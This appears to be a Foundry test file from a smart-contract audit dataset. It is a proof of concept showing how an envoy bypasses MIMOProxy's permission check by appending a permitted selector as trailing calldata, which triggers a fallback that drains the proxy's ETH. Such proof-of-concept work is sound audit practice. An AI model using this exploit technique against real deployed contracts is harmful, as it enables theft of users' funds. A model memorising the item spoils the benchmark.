// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-08-mimo__H4
// Bug: MIMOProxy.execute loads the permission selector via calldataload(data.offset), which reads trailing calldata when data.length < 4 and bypasses envoy permissions.
// Test shows an envoy with permission only for safeFn() crafting empty data plus trailing safeFn.selector to bypass permissions and trigger target fallback(), draining proxy ETH.
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-08-mimo/H4_MIMOAutoAction/MIMOProxy.sol";

contract MockTarget {
    function safeFn() external pure returns (uint256) {
        return 1;
    }

    fallback() external payable {
        (bool ok, ) = payable(msg.sender).call{ value: address(this).balance }("");
        require(ok, "transfer failed");
    }
}

contract MIMOProxy_poc is Test {
    MIMOProxy proxy;
    MockTarget target;
    address envoy = address(0xBEEF);

    function setUp() public {
        proxy = new MIMOProxy();
        proxy.initialize();
        target = new MockTarget();

        // Grant envoy permission ONLY for safeFn(), NOT for fallback (bytes4(0))
        proxy.setPermission(envoy, address(target), MockTarget.safeFn.selector, true);
        vm.deal(address(proxy), 1 ether);
    }

    function test_execute_bypassPermissionViaTrailingCalldata() public {
        assertFalse(proxy.getPermission(envoy, address(target), bytes4(0)));
        assertTrue(proxy.getPermission(envoy, address(target), MockTarget.safeFn.selector));
        assertEq(address(proxy).balance, 1 ether);
        assertEq(envoy.balance, 0);

        vm.startPrank(envoy);
        // Normal call with empty data reverts because selector 0x00000000 is not permitted
        vm.expectRevert();
        proxy.execute(address(target), "");

        // Craft calldata for execute(target, "") with trailing safeFn.selector at data.offset
        bytes memory craftedCalldata = abi.encodePacked(
            abi.encodeWithSelector(proxy.execute.selector, address(target), bytes("")),
            MockTarget.safeFn.selector
        );
        (bool success, ) = address(proxy).call(craftedCalldata);
        assertTrue(success);
        vm.stopPrank();

        // fallback() executed via delegatecall and drained proxy's 1 ether to envoy
        assertEq(address(proxy).balance, 0);
        assertEq(envoy.balance, 1 ether);
    }
}
